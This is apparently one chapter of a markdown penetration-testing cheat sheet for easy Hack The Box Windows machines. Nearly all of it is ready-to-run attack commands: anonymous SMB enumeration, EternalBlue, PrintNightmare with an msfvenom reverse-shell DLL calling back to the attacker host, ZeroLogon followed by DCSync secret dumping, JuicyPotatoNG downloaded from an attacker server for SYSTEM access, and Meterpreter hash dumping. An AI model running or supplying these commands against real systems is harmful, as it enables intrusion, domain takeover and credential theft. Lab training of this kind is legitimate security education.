[◀ Prev: Windows Privilege Escalation](07-privilege-escalation.md) · [🏠 Index](README.md) · [Next: Medium Windows Machines ▶](09-medium-machines.md)

---

# 08 · Easy Windows Machines

### Easy Windows Machine Mindset

Easy Windows machines typically have 1-2 step footholds using a public CVE for a known Windows service, default or found credentials, or simple web vulnerability. Privilege escalation is almost always SeImpersonatePrivilege (potato attacks) for service accounts, AlwaysInstallElevated, or an unquoted service path. If you're spending more than 20 minutes without movement, double-check all ports and try credential reuse on every protocol.

## 8.1 Easy Machine — Standard Attack Workflow

| Step | Action | Expected Finding | Time |
| --- | --- | --- | --- |
| 1 | Fast nmap all ports (-p- -- min-rate 5000) | 445, 80/443, 5985 most common on Easy | 2-3 min |
| 2 | Service scan + SMB null session | Share names, hostname, OS version | 3 min |
| 3 | Add hostname to /etc/hosts | machinename.htb, domain.local | 1 min |
| 4 | Web app + directory fuzzing if port 80/443 | CMS, upload page, admin panel | 5-10 min |
| 5 | SMB share content or public CVE exploit | Credentials, command exec | 5-15 min |
| 6 | WinRM or PSExec to get shell | Basic user shell | 2-3 min |
| 7 | whoami /priv — check token privileges | SeImpersonatePrivilege present | 1 min |
| 8 | JuicyPotatoNG / PrintSpoofer / GodPotato | NT AUTHORITY\SYSTEM | 3-5 min |

## 8.2 Common Easy Machine Foothold Vectors

### SMB Share with Exposed Credentials

```bash
# Enumerate all shares
crackmapexec smb $TARGET --shares -u '' -p ''
smbclient -L //$TARGET -N

# Access readable share and hunt for creds

smbclient //$TARGET/ShareName -N
smb> recurse on
smb> ls
smb> get interesting_file.txt

# Look in IIS/web configs, scripts, documentation
smbclient //$TARGET/inetpub -N
smbclient //$TARGET/Development -N
smbclient //$TARGET/Backup -N
```

### EternalBlue (MS17-010) — Easy Windows Machines

```bash
# Check if vulnerable
nmap --script=smb-vuln-ms17-010 -p 445 $TARGET

# Metasploit (use if manually patched)
msfconsole -q -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS TARGET; set
LHOST tun0; run'

# Manual exploit (more reliable for recent HTB Easy)
# Clone: https://github.com/worawit/MS17-010
python3 checker.py $TARGET
python3 zzz_exploit.py $TARGET

# AutoBlue — all-in-one
git clone https://github.com/3ndG4me/AutoBlue-MS17-010
python3 eternalblue_exploit7.py $TARGET shellcode/sc_x64.bin
```

### PrintNightmare (CVE-2021-34527)

```bash
# Check if vulnerable
rpcdump.py @$TARGET | egrep 'MS-RPRN|MS-PAR'
# If output shows MS-RPRN -> spooler is running -> likely vulnerable

# Exploit — add user with Cube0x0 PoC
git clone https://github.com/cube0x0/CVE-2021-1675

# Create malicious DLL on Kali
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f dll -o
/tmp/evil.dll

# Set up SMB share to host the DLL
impacket-smbserver share /tmp -smb2support

# Run exploit
python3 CVE-2021-1675.py domain.local/user:pass@$TARGET '\\\\LHOST\\share\\evil.dll'
```

### ZeroLogon (CVE-2020-1472)

```bash
# Check if DC is vulnerable (Windows Server < Oct 2020 patch)
python3 zerologon_tester.py DCNAME $TARGET

# Exploit — resets DC machine account password to empty
python3 set_empty_pw.py DCNAME $TARGET

# DCSync after empty password
impacket-secretsdump -just-dc -no-pass DOMAIN/DCNAME\$@$TARGET

# IMPORTANT: Restore machine account after (or machine breaks)
# python3 restorepassword.py DOMAIN/DCNAME@DCNAME -target-ip $TARGET -hexpass
ORIGINAL_HEX
```

## 8.3 Easy Machine — Privilege Escalation Patterns

### Pattern 1 — SeImpersonatePrivilege (Most Common)

```bash
# After getting initial shell (usually service account)
whoami
# Example: iis apppool\defaultapppool

whoami /priv
# SeImpersonatePrivilege        Enabled

# Download JuicyPotatoNG to target
# (New-Object
Net.WebClient).DownloadFile('http://LHOST:8000/JuicyPotatoNG.exe','C:\Temp\jp.exe')

.\JuicyPotatoNG.exe -t * -p 'C:\Windows\System32\cmd.exe' -a '/c whoami >
C:\Temp\out.txt'
type C:\Temp\out.txt
# nt authority\system

# Get SYSTEM reverse shell
.\JuicyPotatoNG.exe -t * -p 'C:\Windows\System32\cmd.exe' -a '/c C:\Temp\shell.exe'
```

### Pattern 2 — Credential in Registry / Config

:: Check common credential locations

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
:: Look for: DefaultUserName, DefaultPassword, AutoAdminLogon

reg query HKLM /f password /t REG_SZ /s 2>nul
reg query HKCU /f password /t REG_SZ /s 2>nul

:: Check web.config files
type C:\inetpub\wwwroot\web.config
findstr /si password C:\inetpub\*.config
```

### Pattern 3 — Metasploit Post-Exploitation

```bash
# Once meterpreter session established
# Check current user
getuid
getprivs

# Auto-suggest privesc
run post/multi/recon/local_exploit_suggester

# Getsystem (tries multiple techniques)
getsystem

# Dump hashes
hashdump
run post/windows/gather/credentials/credential_collector

# Search for passwords in files
run post/windows/gather/enum_files FILETYPES=txt,conf,config,xml,ini
```

---

[◀ Prev: Windows Privilege Escalation](07-privilege-escalation.md) · [🏠 Index](README.md) · [Next: Medium Windows Machines ▶](09-medium-machines.md)
